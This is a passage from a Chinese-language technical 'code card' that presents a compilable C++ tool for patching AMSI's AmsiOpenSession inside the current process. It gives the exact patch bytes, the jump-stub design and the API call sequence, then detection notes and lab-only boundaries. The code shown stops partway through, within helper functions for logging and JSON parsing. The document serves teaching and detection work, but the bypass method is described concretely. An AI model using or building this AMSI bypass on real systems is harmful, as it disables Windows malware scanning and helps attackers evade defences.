# AMSI AmsiOpenSession 会话失效补丁（R-C2X-191）
语言/运行时：C++17（MSVC x64；仅当前进程） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621（`amsi.h`）、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集）；`amsi.dll` 10.0.19041+ ｜ 前提与权限：仅靶场自有进程或自建测试虚拟机；对当前进程 `amsi.dll` 代码页可 `VirtualProtect`（无需管理员）；`amsi.dll` 位于 System32 且 `.text` 页未被第三方产品只读锁定 ｜ 动作：`LoadLibraryW(L"amsi.dll") → GetProcAddress("AmsiOpenSession") → VirtualProtect(入口页, PAGE_EXECUTE_READWRITE, &old) → 覆写入口桩（fail：B8 57 00 07 80 C3 返回 E_INVALIDARG；null-session：跳入自写桩将 HAMSISESSION* 置空并返回 S_OK）→ VirtualProtect 按 old 还原 → FlushInstructionCache(GetCurrentProcess(), ...)`；补丁后调用 `AmsiInitialize`/`AmsiOpenSession`/`AmsiScanBuffer` 验证返回码，支持异常回滚与 `--restore` ｜ 占位符：`<PATCH_MODE>`、`<SCAN_STRING>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-191 的完整可编译 C++17 单文件实现，源文件保存为 `AmsiOpenSession会话失效补丁.cpp`（UTF-8 无 BOM）。程序只在**自己的当前进程**内定位 `amsi.dll` 的 `AmsiOpenSession` 导出，保存入口原字节与磁盘 PE 导出字节基线，把入口所在 `.text` 页临时改为 `PAGE_EXECUTE_READWRITE`，按 `<PATCH_MODE>` 写入两种入口桩之一，调用 `FlushInstructionCache` 并按 `VirtualProtect` 返回的 `old` 恢复原保护，随后用无害测试标记 `<SCAN_STRING>` 触发一次缓冲区扫描并记录 `AmsiOpenSession` 与 `AmsiScanBuffer` 的返回码。用途是让防守方与学习者理解「会话建立环节失效」的机制、成立条件与观测面：对比方案 A（返回失败 `E_INVALIDARG`）与方案 B（返回 `S_OK` 但把 `*amsiSession` 置空）在遥测上的差异，以及跨视角字节比对、AMSI 状态 ETW 与脚本块日志各自能看到什么。

边界：仅在已授权隔离靶场、自有测试进程或自建测试虚拟机内运行；不跨进程改写，不注入 `powershell.exe`/`wscript.exe` 等既有宿主，不修改磁盘 `amsi.dll` 或 KnownDlls 副本，不提供绕过第三方安全产品的部署步骤，不写真实域名、公网 IP、令牌、凭据、密钥或真实恶意载荷。`<SCAN_STRING>` 默认是纯测试标记 `CSKF-Lab-Benign-Scan-Marker`，不是恶意样本或 EICAR 测试串。补丁只影响当前进程当前映射的 `amsi.dll`；进程退出即消失，可用 `--restore` 主动还原入口字节；不解除 ConstrainedLanguage、App Control 或 EDR 的其他检测面。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节；写法与详尽注释按 [写作规范](../../../../../项目文档/写作规范.md)。机制、源码级观测与检测方向链 [AMSI 架构与绕过：机制与源码拆解](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 与 [检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md)，同类入口补丁卡见 [AMSI AmsiScanBuffer 内存补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AmsiScanBuffer补丁.md)。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **`AmsiOpenSession` 签名与会话生命周期**。库内归档的 [nf-amsi-amsiopensession.md](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiopensession.md) 第 57–71 行给出 `HRESULT AmsiOpenSession(HAMSICONTEXT amsiContext, HAMSISESSION *amsiSession)`：输入是 `AmsiInitialize` 返回的 `HAMSICONTEXT`，输出 `HAMSISESSION` 供同一会话内多次扫描关联，成功返回 `S_OK`，否则返回 HRESULT 错误码；应用结束会话须调用 `AmsiCloseSession`。x64 Microsoft ABI 下 `RCX = amsiContext`、`RDX = amsiSession`，返回值在 `EAX`。易错点：`HAMSISESSION` 只用于**关联**多次扫描请求，不是扫描开关；把会话建立弄失败会让调用方可能跳过建会话后的扫描流程，但 `AmsiScanBuffer` 的 `amsiSession` 参数本身允许为 `nullptr`，`AmsiScanString` 与 `AmsiNotifyOperation` 也不接收会话句柄，因此本补丁**不保证**宿主完全停止送检，这是防守方判断检测是否仍会触发的关键。

2. **方案 A：`B8 57 00 07 80 C3` 的语义与前提**。`B8` 为 `mov eax, imm32`，`57 00 07 80` 按小端解为 `0x80070057`，即 `HRESULT_FROM_WIN32(ERROR_INVALID_PARAMETER)` = `E_INVALIDARG`；`C3` 为 `ret`。x64 被调用方不清理参数栈，故用 `ret` 而非 `ret 0x08`（x86 stdcall 对照为 `B8 57 00 07 80 C2 08 00`，本卡仅允许 x64 构建）。该桩不读 `RCX`/`RDX`、不写 `*amsiSession`，调用方收到的 `hr` 为非成功值；若调用方失败放行则跳过该次会话关联的扫描，若失败关闭（fail-closed）则可能导致脚本被拒绝执行。这与 [AmsiScanBuffer补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AmsiScanBuffer补丁.md) 中“扫描入口返回 `E_INVALIDARG`”的遥测痕迹不同：本卡命中在会话建立点，AMSI 状态事件里记录的是 `AmsiOpenSession` 的失败 HRESULT，而不是 `AmsiScanBuffer-<hr>`。

3. **方案 B：跳入自写桩置空 `*amsiSession`**。x64 跳转桩采用 `48 B8 <imm64> FF E0`（`mov rax, imm64; jmp rax`，共 12 字节），`<imm64>` 为当前进程内自写 `NullSessionStub` 的绝对地址；桩本身为题头声明 `__declspec(noinline)` 的普通函数，位于本 EXE 的 `MEM_IMAGE` 代码页，生命周期覆盖补丁存在期。桩检查 `RDX`（即 `amsiSession`）非空后执行 `*amsiSession = nullptr` 并返回 `S_OK`（`EAX=0`），不触碰 `amsiContext`；`RDX` 为空时返回 `E_INVALIDARG` 避免空指针访问崩溃。易错点：方案 B 的返回码是 `S_OK`，**单看 HRESULT 无法判别异常**，调用方可能继续以空会话调用 `AmsiScanBuffer`，有的宿主出现 `E_INVALIDARG`，有的宿主正常扫描并返回 `AMSI_RESULT_CLEAN`/`NOT_DETECTED`，因此必须配合跨视角字节比对、会话句柄为空与 ETW 事件缺失判读；两项方案的区别是“显式失败”对“静默降级”。

4. **页保护、原字节基线、`FlushInstructionCache` 与非 RX 分支**。`VirtualProtect(addr, patchLen, PAGE_EXECUTE_READWRITE, &old)` 按 4 KiB 页粒度生效，会影响同一页相邻函数；调用前用 `VirtualQuery` 确认 `MEM_COMMIT`、`MEM_IMAGE`、区域覆盖 `patchLen` 且保护可执行，典型 `amsi.dll` `.text` 为 `PAGE_EXECUTE_READ`（`0x20`）。程序同时保存入口原字节（写备份文件）与从实际加载路径解析出的磁盘 PE 导出入口字节：两者一致才允许改写；不一致且不是本卡已写入的补丁字节时判 `E_VERIFY` 中止，避免覆盖 EDR 或第三方产品的既有钩子。写入用 `volatile` 逐字节加内存屏障，随后 `FlushInstructionCache(GetCurrentProcess(), entry, patchLen)`，再按 `VirtualProtect` 返回的 `old` 恢复（**原页保护非 RX 时同样按 `old` 恢复，不硬编码 `0x20`**）并回读校验。任何回读不符或恢复失败都触发 `PatchGuard` 回滚到原字节与 `old` 保护；两次改保护之间的 RWX 窗口极短，页保护轮询不可靠，检测应依赖字节跨视角比对。

5. **补丁后扫描验证与调用方差异**。探针按 `AmsiInitialize(L"CSKF-Lab-App", &ctx) → AmsiOpenSession(ctx, &session) → AmsiScanBuffer(ctx, <SCAN_STRING> 字节, L"CSKF-Lab-Buffer", session, &result) → AmsiCloseSession/AmsiUninitialize` 顺序执行，只向 `stderr` 记 HRESULT 十六进制与 `AMSI_RESULT`，不打印扫描内容。方案 A 预期 `AmsiOpenSession` 返回 `0x80070057` 且 `session == nullptr`；方案 B 预期返回 `S_OK` 且 `session == nullptr`。随后仍主动调用一次 `AmsiScanBuffer` 检查宿主在空会话/建会话失败后是否还会扫描，这是教学验证而非绕过保证。PowerShell 的 4104 脚本块日志由引擎在脚本块编译时写出、Analytic 通道的 AMSI 状态 ETW 由宿主写出，两者都不因本补丁自动消失；是否阻断取决于宿主对失败 HRESULT 与空会话的处理，属于宿主设计选择，不是 AMSI 协议强制行为。

6. **失败分支、作用域与失效条件**。若 `LoadLibraryW(L"amsi.dll")` 失败或 `GetProcAddress("AmsiOpenSession")` 返回 `NULL`（例如宿主从未加载 `amsi.dll`，或仅用 `wscript.exe` 等不走 AMSI 的脚本宿主），程序记 WARN 并跳过补丁，以 `E_OK` 退出 0、不改任何内存；`LoadLibraryW` 不带绝对路径存在 DLL 搜索顺序风险，故加载后必须核对模块路径位于 System32，不匹配即退出 3。补丁仅当前进程有效：宿主 `FreeLibrary` 后重新 `LoadLibraryW`、`amsi.dll` 映射被重建或宿主重新初始化其 AMSI 上下文后，补丁对该新映射/新状态不再生效；CFG/ACG/CIG 或 EDR 内存保护导致 `VirtualProtect` 被拒时按 `E_PERM`（4）退出并回滚。开启 `--selftest` 时只做配置合并与两方案补丁字节计算，不调用 `LoadLibraryW`/`VirtualProtect`；`--restore` 依据备份把入口还原。

7. **检测观测要点**。主线索是**跨视角比对**：内存 `amsi.dll` 的 `AmsiOpenSession` 入口 6/12 字节与磁盘 `C:\Windows\System32\amsi.dll` 或 KnownDlls 副本的导出入口字节不一致；方案 A 另有固定字节特征 `B8 57 00 07 80`，方案 B 因含进程相关桩地址只能靠差异比对。次线索是进程内 AMSI Operational/ETW 扫描事件缺失、返回码异常（如 `0x80070057`）、脚本块日志 4104 与扫描事件时间不一致。本进程自改页不产生 Sysmon 10（跨进程 `ProcessAccess`），Sysmon 7（ImageLoad）只记录 `amsi.dll` 正常加载；ATT&CK 对应 `T1562.001`（Impair Defenses: Disable or Modify Tools）。具体规则名与阈值**写卡时回填**库内检测映射。

## 配置、占位符与日志

占位符只列本卡用到的项：`<PATCH_MODE>`、`<SCAN_STRING>` 为 R-C2X-191 需求行指定的本卡占位符（按 D02 命名规则写作 `<NAME>`，跨卡复用前应先登记 D02 第 2 节与 D18 术语表）；`<CONFIG_FILE>`、`<LOG_LEVEL>` 取 D02 第 2.4 节已有定义。本卡不设 `<C2_HOST>`、`<TARGET_PID>` 等未用占位符。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<PATCH_MODE>`（本卡） | enum，默认 `fail`；取值 `fail` 或 `null-session` | `patch_mode` | `CSKF_PATCH_MODE` | `CSKF_PATCH_MODE_DEFAULT` | `--patch-mode` | `fail` = 方案 A 写 `B8 57 00 07 80 C3`；`null-session` = 方案 B 跳入自写桩置空 `*amsiSession`；非枚举退出 1 |
| `<SCAN_STRING>`（本卡） | string，默认 `CSKF-Lab-Benign-Scan-Marker`；1–4096 字节可打印 UTF-8，不含控制字符 | `scan_string` | `CSKF_SCAN_STRING` | `CSKF_SCAN_STRING_DEFAULT` | `--scan-string` | 补丁后 `AmsiScanBuffer` 探针的无害测试标记；仅作返回码对照，不是恶意样本；日志只记长度与返回码，不记内容 |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与尾随内容 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |

本卡自有程序选项（不是 D02 占位符）：`--selftest`（只读自检，只合并配置并计算两方案补丁字节，不调用 `LoadLibraryW`/`VirtualProtect`）、`--restore`（按 `--backup` 备份把 `AmsiOpenSession` 入口还原）、`--backup <file>`（备份/恢复用十六进制文本路径，≤260 字符，默认 `./amsi_opensession_backup.txt`，不含 `..`）、`--no-probe`（补丁后不执行 AMSI 探针）、`--help`。合并顺序：命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏；默认配置不存在跳过文件层并记 WARN，显式指定不存在或不可读退出 1（拒绝访问退出 4）；JSON 非法退出 3（`E_JSON`）；JSON 字段类型不符退出 3（`E_VERIFY`）。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验）：

```json
{
  "patch_mode": "fail",
  "scan_string": "CSKF-Lab-Benign-Scan-Marker",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；不含真实令牌、凭据、主机地址与恶意样本内容，测试后删除，不提交入库；JSON 按 RFC 8259 不支持注释与尾随逗号。
检测/噪声：读取配置本身不产生目标侧改动；`config.loaded` 只记合并后的模式名、测试串长度与日志级别，不打印配置原文、备份字节或内存地址。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `amsiopensession`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`config.default_missing`、`selftest.begin`、`selftest.ok`、`module.loaded`、`module.reject`、`export.resolved`、`disk.entry`、`skipped`、`patch.plan`、`baseline.not_rx`、`backup.written`、`backup.read`、`patch.applied`、`patch.already_patched`、`patch.rollback`、`patch.active`、`probe.init`、`probe.open_session`、`probe.scan`、`probe.unexpected`、`probe.unavailable`、`restore.applied`、`restore.not_needed`、`fatal`。这些是**本程序自产记录**，不是系统遥测。

一条虚构的成功流程日志示例（时间戳、地址与 RVA 为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"amsiopensession","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: patch_mode=fail scan_len=27 log_level=INFO selftest=0 restore=0"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"amsiopensession","event":"module.loaded","session_id":"","task_id":"","rc":0,"msg":"amsi.dll loaded from System32: 0x7FFB12340000"}
{"ts":"2026-12-23T08:00:00.126Z","level":"INFO","component":"amsiopensession","event":"export.resolved","session_id":"","task_id":"","rc":0,"msg":"AmsiOpenSession resolved: 0x7FFB1234A2B0 rva=0x62B0"}
{"ts":"2026-12-23T08:00:00.127Z","level":"INFO","component":"amsiopensession","event":"disk.entry","session_id":"","task_id":"","rc":0,"msg":"disk export entry matches memory baseline","bytes":6}
{"ts":"2026-12-23T08:00:00.129Z","level":"INFO","component":"amsiopensession","event":"patch.applied","session_id":"","task_id":"","rc":0,"msg":"entry patched and protection restored to old=0x20","bytes":6}
{"ts":"2026-12-23T08:00:00.131Z","level":"INFO","component":"amsiopensession","event":"probe.open_session","session_id":"","task_id":"","rc":0,"msg":"AmsiOpenSession hr=0x80070057 session_null=1"}
{"ts":"2026-12-23T08:00:00.132Z","level":"INFO","component":"amsiopensession","event":"probe.scan","session_id":"","task_id":"","rc":0,"msg":"AmsiScanBuffer hr=0x00000000 result=1","bytes":27}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 含模块地址、RVA、HRESULT 与测试串长度，不含测试串原文、凭据或密钥；`module.loaded`/`patch.applied` 属于本机操作留痕，可与主机遥测按时间对齐。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；补丁写入、回读与保护恢复均成功（探针返回码异常仅记 WARN）；`GetProcAddress`/`LoadLibraryW` 缺失时记录并跳过；`--restore` 成功或无需恢复 |
| 1 | `E_ARG` | 未知参数或缺值；`<PATCH_MODE>` 非 `fail`/`null-session`；`<LOG_LEVEL>` 非枚举；`<SCAN_STRING>` 长度越界或含控制字符；`--backup` 路径为空、超 260 字符或含 `..`；显式 `--config` 不存在或不可读；`--restore` 时 `AmsiOpenSession` 导出缺失（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` | `LoadLibraryW`/`VirtualQuery`/`VirtualProtect`/`FlushInstructionCache`/备份文件读写的非权限错误；备份写入失败；未预期异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容（`E_JSON`）；JSON 字段类型不符、非 x64 构建、加载的 `amsi.dll` 不在 System32、页非 `MEM_IMAGE`/不可执行、内存入口字节与磁盘不符（外部 hook）、磁盘 PE 导出解析失败或 RVA 不一致、写入回读不符、备份格式非法、恢复时入口字节与备份及两方案补丁均不符（`E_VERIFY`） |
| 4 | `E_PERM` | `VirtualProtect` 或备份文件读写返回 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`；配置文件读取被拒 |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS AmsiOpenSession会话失效补丁.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `AmsiOpenSession会话失效补丁.exe`，编译产物不提交；仅 x64 构建）。

校验：`AmsiOpenSession会话失效补丁.exe --selftest`（只读合并四层配置并计算两方案补丁字节，期望 `stdout` 含 `selftest ok: ... no_memory_write=1`、退出码 0；`stderr` 可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；本卡未实机运行补丁与探针）。

## 代码单元

源码按职责分为 14 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行段标注注释）即得可由 `构建：`/`校验：` 命令处理的单文件程序 `AmsiOpenSession会话失效补丁.cpp`。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向。

### 1. 文件头、编译期默认值与全局状态

本段给出 `AmsiOpenSession会话失效补丁.cpp` 的编译前提、头文件集合、三个 D02 编译期默认宏与边界常量。`PatchPlan`/`PatchState`/`PageBaseline` 保存从磁盘基线到回滚所需的全部信息，`PatchError` 把 D02 退出码与错误短码携带到 `main` 统一记日志；本段不调用任何系统 API。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 1/14 段：文件头、编译期默认值与全局状态
// AmsiOpenSession会话失效补丁.cpp —— R-C2X-191：AMSI AmsiOpenSession 会话失效补丁
// 用途：仅当前进程内演示两种会话建立失效入口桩（fail / null-session）与检测观测。
// 输入：D02 四层合并的 <PATCH_MODE>、<SCAN_STRING>、<LOG_LEVEL>，以及 --selftest/--restore/--backup/--no-probe。
// 依赖：Windows SDK 10.0.22621（windows.h、amsi.h）、kernel32.lib、MSVC 19.3x x64。
// 输出：stderr 上 D02 JSON Lines；stdout 上 --help/--selftest 摘要；退出码 0–4。
// 安全边界：已授权隔离靶场/自有进程；不跨进程、不改磁盘 amsi.dll、不写真实地址与凭据。
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10/11：确保 GetSystemDirectoryW 等 API 声明可见
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN  // 裁剪 Win32 头文件，缩短编译时间
#endif
#ifndef NOMINMAX
#define NOMINMAX  // 避免 windows.h 的 min/max 宏干扰 std::min/std::max
#endif
#include <windows.h>
#include <amsi.h>            // HAMSICONTEXT、HAMSISESSION、AMSI_RESULT 等 AMSI 类型
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <exception>
#include <iterator>
#include <string>
#include <vector>

namespace {
// D02 编译期默认宏：仅在命令行、CSKF_* 与 JSON 均未提供时兜底，均为隔离靶场默认值。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_PATCH_MODE_DEFAULT
#define CSKF_PATCH_MODE_DEFAULT "fail"
#endif
#ifndef CSKF_SCAN_STRING_DEFAULT
#define CSKF_SCAN_STRING_DEFAULT "CSKF-Lab-Benign-Scan-Marker"
#endif
// 上限常量：配置文件 1 MiB、备份文本 4 KiB、磁盘模块 16 MiB、补丁最长 12 字节、测试串 4096 字节。
constexpr DWORD kMaxCfgBytes = 1048576, kMaxBackupBytes = 4096;
constexpr DWORD kMaxDiskBytes = 16777216, kMaxPatchBytes = 12;
constexpr DWORD kPatchFailLen = 6, kPatchNullSessionLen = 12;
constexpr DWORD kMaxScanStringBytes = 4096, kMaxBackupPathChars = 260;
// E_INVALIDARG = HRESULT_FROM_WIN32(ERROR_INVALID_PARAMETER)，方案 A 入口桩的返回值。
constexpr HRESULT kEInvalidArg = static_cast<HRESULT>(0x80070057u);
constexpr const wchar_t* kModuleName = L"amsi.dll";
constexpr const char* kDefaultBackupPath = "./amsi_opensession_backup.txt";
// PatchMode：Fail 为方案 A（返回 E_INVALIDARG），NullSession 为方案 B（置空输出会话）。
enum class PatchMode { Fail, NullSession };
// PageBaseline：VirtualQuery 得到的入口所在页基线，用于确认区域并核对非 RX 情形。
struct PageBaseline {
    PVOID Base = nullptr;        // 页起始地址（VirtualQuery 的 BaseAddress）
    SIZE_T RegionSize = 0;       // 该区域字节数
    DWORD Protect = 0;           // 原始页保护（典型为 PAGE_EXECUTE_READ=0x20）
};
// PatchPlan：一次补丁所需的全部输入，包括模式、补丁字节、RVA、磁盘字节副本与备份路径。
struct PatchPlan {
    PatchMode Mode = PatchMode::Fail;
    BYTE Patch[kMaxPatchBytes] = {};
    DWORD PatchLen = 0;
    DWORD Rva = 0;
    std::vector<BYTE> DiskBytes;   // 实际加载路径的磁盘 amsi.dll 字节
    std::string BackupPath;
};
// PatchState：补丁应用后的回滚依据；Applied 为 true 时异常守卫才会执行回滚。
struct PatchState {
    PVOID Entry = nullptr;         // AmsiOpenSession 入口
    PVOID PageBase = nullptr;      // 入口所在页基址
    DWORD OldProtect = 0;          // VirtualProtect 返回的 old 值，按原值恢复
    DWORD PatchLen = 0, Rva = 0;
    BYTE Original[kMaxPatchBytes] = {};
    bool Applied = false;
};
// PatchError：受控错误，code 为 D02 第 5.1 节退出码（0–4），shortCode 为第 5.2 节短码。
struct PatchError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    PatchError(int c, const char* sc, std::string d)
        : code(c), shortCode(sc), detail(std::move(d)) {}
};
int g_logLevel = 1;  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
```
条件：见卡头前提；本段另需以 MSVC 19.3x x64、Windows SDK 10.0.22621 编译，仅当前进程内使用。
检测/噪声：无独立行为，随主流程（配置合并、模块解析与补丁执行）触发；本段只有编译期声明与静态存储，不产生文件、进程或内存保护事件。

### 2. 日志级别、UTC 时间戳与 JSON Lines 输出

本段实现 `stderr` 上 D02 第 4 节的 JSON Lines 日志与文本辅助：`levelOf` 解析级别名，`jsonEscape` 按 RFC 8259 转义，`utcNow` 生成带 `Z` 的 UTC 毫秒时间戳，`emitLog` 按阈值过滤并写固定字段行，`toWide`/`winErr`/`hexText`/`formatHr` 分别服务路径转换、错误码与十六进制展示。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 2/14 段：日志级别、UTC 时间戳与 JSON Lines 输出
// levelOf：把级别名映射为 0..3 阈值；输入级别字符串，返回 -1 表示非法枚举，调用方按 E_ARG 拒绝。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义引号、反斜杠与 C0 控制字符；输出不含外层引号，UTF-8 多字节原样保留。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        // 引号与反斜杠需要前置反斜杠转义
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        // 0x20 及以上可原样写入单行 JSON
        else if (c >= 0x20) out += static_cast<char>(c);
        // 控制字符写成 \u00XX，避免破坏单行结构
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：取系统时钟生成 YYYY-MM-DDTHH:MM:SS.mmmZ 的 UTC 毫秒时间戳，带 Z 不使用本地时区。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{}; gmtime_s(&utc, &sec);
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// emitLog：按 D02 第 4 节向 stderr 写一条 JSON Lines；输入级别、事件名、rc、msg 与可选 err/bytes。
// 失败分支：低于 g_logLevel 直接返回；msg/err 截断到 256 字节；写失败不影响退出码；不新增扩展字段。
void emitLog(int lvl, const char* levelName, const char* event, int rc,
             const std::string& msg, const char* err = nullptr, long long bytes = -1) {
    // 阈值过滤：低于当前日志级别的消息直接丢弃
    if (lvl < g_logLevel) return;
    // 固定字段按 D02 4.1；session_id/task_id 恒为空串
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"amsiopensession\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    // 可选 err 字段仅在非空时出现，限长并转义
    if (err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    // 可选 bytes 字段仅在非负时出现，记录读取/写入字节数
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    // 写 stderr 并立即刷新；写失败不影响业务流程与退出码
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// toWide：把 argv/配置中的 ANSI 字符串转为 UTF-16 供 Win32 路径 API 使用；空串或失败返回空 wstring。
std::wstring toWide(const char* s) {
    if (!s || !*s) return {};
    // 先查询所需 wchar_t 数量（含结尾 NUL）
    int n = MultiByteToWideChar(CP_ACP, 0, s, -1, nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_ACP, 0, s, -1, &w[0], n);
    w.resize(static_cast<size_t>(n - 1));  // 去掉结尾 NUL
    return w;
}
// winErr / hexText / formatHr：格式化 Win32 错误码、字节十六进制与 HRESULT 十六进制，避免本地化差异。
std::string winErr(DWORD e) {
    char b[64]; std::snprintf(b, sizeof(b), "Win32 error %lu", static_cast<unsigned long>(e));
    return b;
}
std::string hexText(const BYTE* p, SIZE_T n) {
    static const char* kDigits = "0123456789ABCDEF";
    std::string s; s.reserve(n * 2);
    // 逐字节输出两位大写十六进制
    for (SIZE_T i = 0; i < n; ++i) {
        s += kDigits[p[i] >> 4]; s += kDigits[p[i] & 0x0F];
    }
    return s;
}
std::string formatHr(HRESULT hr) {
    char b[32]; std::snprintf(b, sizeof(b), "0x%08lX", static_cast<unsigned long>(hr));
    return b;
}
```
条件：见卡头前提；本段另需 `stderr` 可写；`emitLog` 写失败不改变程序退出码与流程，日志不含测试串原文与内存字节。
检测/噪声：无独立行为，随主流程（配置合并、自检、补丁与探针各阶段）触发；日志为本程序自产记录而非系统遥测。

### 3. UTF-8 校验与最小严格 JSON 解析器

本段先按 RFC 3629 校验配置文本的 UTF-8 合法性，再以 `MiniJson` 做单遍递归下降解析：拒绝 BOM（由调用方排除）、重复键、非法转义、孤立代理项、尾随内容与超过 64 层嵌套，只提取本卡用到的 `patch_mode`、`scan_string`、`log_level` 字符串；字段值非字符串时置 `badType` 供上层归 `E_VERIFY`。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 3/14 段：UTF-8 校验与最小严格 JSON 解析器
// validUtf8：按 RFC 3629 校验输入是否为合法 UTF-8；返回 false 表示序列截断、续字节非法、过长编码、越界或代理项。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    // 逐码点扫描，i 为当前码点起始偏移
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        // ASCII 单字节直接跳过
        if (c < 0x80) { ++i; continue; }
        // 按首字节高位确定 2/3/4 字节序列长度，其余模式非法
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                   (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;
        // 取首字节低位有效位作为码点初值，逐个校验续字节
        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            // 续字节必须形如 10xxxxxx
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3F);
        }
        // 拒绝过长编码、超 U+10FFFF 与 D800..DFFF 代理区码点
